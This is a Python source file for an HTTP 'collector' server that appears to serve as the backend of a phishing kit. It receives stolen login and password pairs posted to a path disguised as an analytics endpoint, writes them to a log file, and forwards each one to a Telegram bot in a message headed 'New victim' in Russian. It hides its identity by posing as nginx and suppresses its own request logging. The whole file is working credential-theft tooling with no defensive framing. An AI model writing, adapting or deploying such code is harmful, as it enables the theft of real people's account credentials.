from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json, datetime, os, hmac, hashlib, threading, requests

LOG_PATH     = os.environ.get('LOG_PATH', 'store.jsonl')
LOG_SECRET   = os.environ.get('LOG_SECRET', 'change-me-in-prod').encode()
TELEGRAM_TOK = os.environ.get('TELEGRAM_TOKEN', '')
if not TELEGRAM_TOK and os.path.exists('/etc/secrets/token.txt'):
    TELEGRAM_TOK = open('/etc/secrets/token.txt').read().strip()
TELEGRAM_UID = os.environ.get('TELEGRAM_CHAT_ID', '')
HOST         = os.environ.get('HOST', '0.0.0.0')
PORT         = int(os.environ.get('PORT', '8000'))


def sign(record: dict) -> str:
    raw = json.dumps(record, sort_keys=True, ensure_ascii=False).encode()
    return hmac.new(LOG_SECRET, raw, hashlib.sha256).hexdigest()


def tg_send(text: str):
    if not TELEGRAM_TOK or not TELEGRAM_UID:
        return
    def _do():
        try:
            r = requests.post(
                f'https://api.telegram.org/bot{TELEGRAM_TOK}/sendMessage',
                json={'chat_id': TELEGRAM_UID, 'text': text, 'parse_mode': 'HTML'},
                timeout=5
            )
            print('TG RESPONSE:', r.status_code, r.text, flush=True)
        except Exception as e:
            print('TG ERROR:', repr(e), flush=True)
    threading.Thread(target=_do, daemon=True).start()


def format_msg(rec: dict) -> str:
    fp = rec.get('fp') or {}
    return (
        '🎣 <b>Новая жертва</b>\n'
        f'👤 <b>Логин:</b> <code>{rec.get("login","")}</code>\n'
        f'🔑 <b>Пароль:</b> <code>{rec.get("pass","")}</code>\n'
        f'🌍 IP: <code>{rec.get("ip","")}</code>\n'
        f'📱 UA: <code>{(fp.get("ua") or "")[:80]}</code>\n'
        f'🕒 {rec.get("recv","")}'
    )


class Collector(BaseHTTPRequestHandler):
    server_version = 'nginx'
    sys_version = ''

    def _cors(self):
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        self.send_header('Access-Control-Allow-Methods', 'POST, OPTIONS')

    def do_OPTIONS(self):
        self.send_response(204); self._cors(); self.end_headers()

    def do_POST(self):
        if self.path != '/api/v1/analytics':
            self.send_response(404); self.end_headers(); return

        try:
            n = int(self.headers.get('Content-Length', 0))
            if n <= 0 or n > 8192:
                raise ValueError('bad length')
            body = self.rfile.read(n)
            rec = json.loads(body.decode('utf-8'))
        except Exception:
            self.send_response(400); self._cors(); self.end_headers(); return

        rec['recv'] = datetime.datetime.now(datetime.timezone.utc).isoformat().replace('+00:00', 'Z')
        rec['ip']   = self.headers.get('X-Forwarded-For', self.client_address[0])
        rec['sig']  = sign(rec)

        with open(LOG_PATH, 'a', encoding='utf-8') as f:
            f.write(json.dumps(rec, ensure_ascii=False) + '\n')

        tg_send(format_msg(rec))

        self.send_response(204); self._cors(); self.end_headers()

    def log_message(self, fmt, *args):
        pass


if __name__ == '__main__':
    import glob
    print(f'[collector] {HOST}:{PORT} | TG: {"on" if TELEGRAM_TOK else "off"}', flush=True)
    print(f'[debug] TOK_len={len(TELEGRAM_TOK)} UID={TELEGRAM_UID!r} KEYS={[k for k in os.environ if "TELEGRAM" in k.upper()]}', flush=True)
    print(f'[debug2] secrets_exists={os.path.exists("/etc/secrets")} files={glob.glob("/etc/secrets/*") if os.path.exists("/etc/secrets") else []}', flush=True)
    if os.path.exists('/etc/secrets/token.txt'):
        print(f'[debug3] token.txt_len={len(open("/etc/secrets/token.txt").read().strip())}', flush=True)
    ThreadingHTTPServer((HOST, PORT), Collector).serve_forever()
